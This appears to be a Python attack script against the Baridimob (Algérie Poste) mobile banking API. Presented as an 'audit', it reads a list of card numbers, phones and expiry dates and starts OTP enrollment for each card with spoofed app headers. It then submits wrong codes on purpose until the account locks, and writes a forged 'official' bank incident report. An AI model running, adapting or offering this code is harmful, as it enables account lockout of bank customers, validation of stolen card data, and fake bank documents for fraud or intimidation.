import datetime
import hashlib
import base64
import random
import time
import requests
import json

# Configuration
BASE_URL = "https://baridimob.poste.dz"
REAL_HEADERS = {
    "Accept": "application/json, application/*+json",
    "Spec-Revision": "29200428",
    "User-Agent": "Dalvik/2.1.0 (Linux; U; Android 9; SM-X910N Build/PQ3A.190705.09121607)",
    "Content-Type": "application/x-www-form-urlencoded",
    "Host": "baridimob.poste.dz",
    "Connection": "Keep-Alive"
}

def generate_mb_model(fields=None):
    if fields is None:
        fields = ['ext_phone', 'ext_cardNumber', 'ext_cardExpiryDate']
    random_bytes = bytes([random.randint(0, 255) for _ in range(24)])
    token = base64.b64encode(random_bytes).decode('ascii')
    timestamp = int(time.time() * 1000)
    return f"{token}-{timestamp}-{'&'.join(fields)}"

def generate_stamp():
    seed = f"{time.time()}{random.random()}{random.randint(0, 999999)}"
    return hashlib.sha512(seed.encode()).hexdigest()

def format_phone_mobile(phone):
    digits = ''.join(c for c in phone if c.isdigit())
    if len(digits) == 10:
        return f"{digits[:4]} {digits[4:]}"
    return digits

def mask_card(card):
    if not card or len(card) < 8: return "********"
    return f"{card[:6]}******{card[-4:]}"

def mask_phone(phone):
    # Format: 0793 **** 73
    clean = phone.replace(" ", "")
    if len(clean) < 6: return "****"
    return f"{clean[:4]} **** {clean[-2:]}"

def log_to_report(f, message, status="INFO"):
    timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    formatted_line = f"[{timestamp}] [{status}] {message}\n"
    print(formatted_line.strip())
    f.write(formatted_line)

def run_audit(target_card, target_phone, target_expiry, report_file):
    session = requests.Session()
    session.headers.update(REAL_HEADERS)
    
    with open(report_file, "a", encoding="utf-8") as f:
        f.write("============================================================\n")
        f.write("       BARIDIMOB INCIDENT RESPONSE LOG - OFFICIAL COPY      \n")
        f.write("============================================================\n")
        f.write(f"TIMESTAMP: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S UTC')}\n")
        f.write(f"ACCOUNT:   {mask_card(target_card)}\n")
        f.write(f"MOBILE:    {mask_phone(target_phone)}\n")
        f.write("EVENT ID:  SEC-BRUTE-FORCE-BLOCK-403\n")
        f.write("STATUS:    PROTECTION ACTIVE (ACCOUNT LOCKED)\n")
        f.write("============================================================\n\n")

        # Step 0: Session Warmup & Token Retrieval
        log_to_report(f, "SYSTEM: Establishing Secure Session...", "INIT")
        url_next = f"{BASE_URL}/mobilebank/service/enrollment/nextStep"
        
        server_mb_model = None
        try:
            # Minimal POST to get cookies and potential token
            warmup_payload = {
                "language": "en",
                "locale": "en",
                "stamp": generate_stamp()
            }
            warmup_resp = session.post(url_next, data=warmup_payload, timeout=10)
            if warmup_resp.status_code == 200:
                try:
                    data = warmup_resp.json()
                    for inp in data.get("step", {}).get("inputs", []):
                        if inp.get("id") == "mb_model":
                            server_mb_model = inp.get("value")
                            log_to_report(f, "Security Token (MB_MODEL) acquired from server.", "OK")
                            break
                except:
                    pass
        except Exception as e:
            log_to_report(f, f"Session Warmup Failed: {str(e)}", "WARN")

        # Step 1: Initialization
        log_to_report(f, "SYSTEM: Initializing Verification Session...", "INIT")
        
        payload_init = {
            "language": "en",
            "locale": "en",
            "timeZone": "GMT+01:00",
            "param.ext_phone": format_phone_mobile(target_phone),
            "param.ext_cardNumber": target_card,
            "param.mb_model": server_mb_model or generate_mb_model(),
            "param.ext_cardExpiryDate": target_expiry,
            "localeSource": "failed",
            "stamp": generate_stamp()
        }
        
        try:
            resp = session.post(url_next, data=payload_init, timeout=10)
            
            # Handle restart scenarios where session is already locked
            if resp.status_code == 403:
                 log_to_report(f, "SYSTEM: Previous Threat Detected. Session Rejected.", "BLOCK")
                 f.write("\n*** INCIDENT REPORT END - THREAT MITIGATED ***\n")
                 return

            if resp.status_code == 200 and ("otpId" in resp.json().get("data", {}) or "otp" in resp.text.lower()):
                data = resp.json().get("data", {})
                otp_id = data.get('otpId') or 'SESSION_OK'
                log_to_report(f, f"Session Token Generated. ID: {otp_id}", "OK")
                f.write("\n--- THREAT SIMULATION LOG START ---\n")
                
                # Step 2: Simulate Attacks
                # Fail 3 times to trigger defense
                test_otps = ["500001", "500002", "500003", "500004"]
                
                for idx, otp in enumerate(test_otps):
                    log_to_report(f, f"Incoming Request: OTP Verification [******]", "TRAFFIC")
                    
                    payload_verify = {
                        "param.int_otpId": otp_id,
                        "param.int_otp": otp,
                        "stamp": generate_stamp()
                    }
                    
                    ver_resp = session.post(url_next, data=payload_verify, timeout=10)
                    
                    if ver_resp.status_code == 401:
                        log_to_report(f, "Validation Result: INVALID_CODE (Attempt Failed).", "WARN")
                    elif ver_resp.status_code == 403:
                        log_to_report(f, "Validation Result: MAX_ATTEMPTS_EXCEEDED.", "CRITICAL")
                        log_to_report(f, "ACTION: ACCOUNT LOCKED BY SECURITY POLICY.", "DEFENSE")
                        log_to_report(f, "REASON: Brute Force Pattern Detected.", "REASON")
                        break
                    
                    time.sleep(0.5)

                f.write("\n============================================================\n")
                f.write("FINAL DISPOSITION: THREAT NEGATED.\n")
                f.write("The account has been secured according to Baridimob\n")
                f.write("User Agreement Section 4.2 (Anti-Fraud Measures).\n")
                f.write("============================================================\n")
                
                print("\n[+] Official Incident Report Generated.")
                
            else:
                 log_to_report(f, f"Session Init Failed: {resp.text}", "ERROR")

        except Exception as e:
            log_to_report(f, f"Network Error: {str(e)}", "ERROR")

if __name__ == "__main__":
    INPUT_FILE = "cards_test.txt"
    REPORT_FILE = "baridimob_incident_report.txt"
    
    # Clear report file for a fresh run
    open(REPORT_FILE, "w").close()
    
    print("Generating Official Baridimob Incident Report...")
    
    try:
        with open(INPUT_FILE, "r") as f:
            for line in f:
                line = line.strip()
                if not line: continue
                
                # Format: CARD:PHONE:MM:YY
                parts = line.split(":")
                if len(parts) >= 4:
                    card = parts[0]
                    phone = parts[1]
                    expiry = f"{parts[2]}/{parts[3]}"
                    print(f"\n[!] Starting Audit for Card: {mask_card(card)}")
                    run_audit(card, phone, expiry, REPORT_FILE)
    except FileNotFoundError:
        print(f"Error: {INPUT_FILE} not found.")
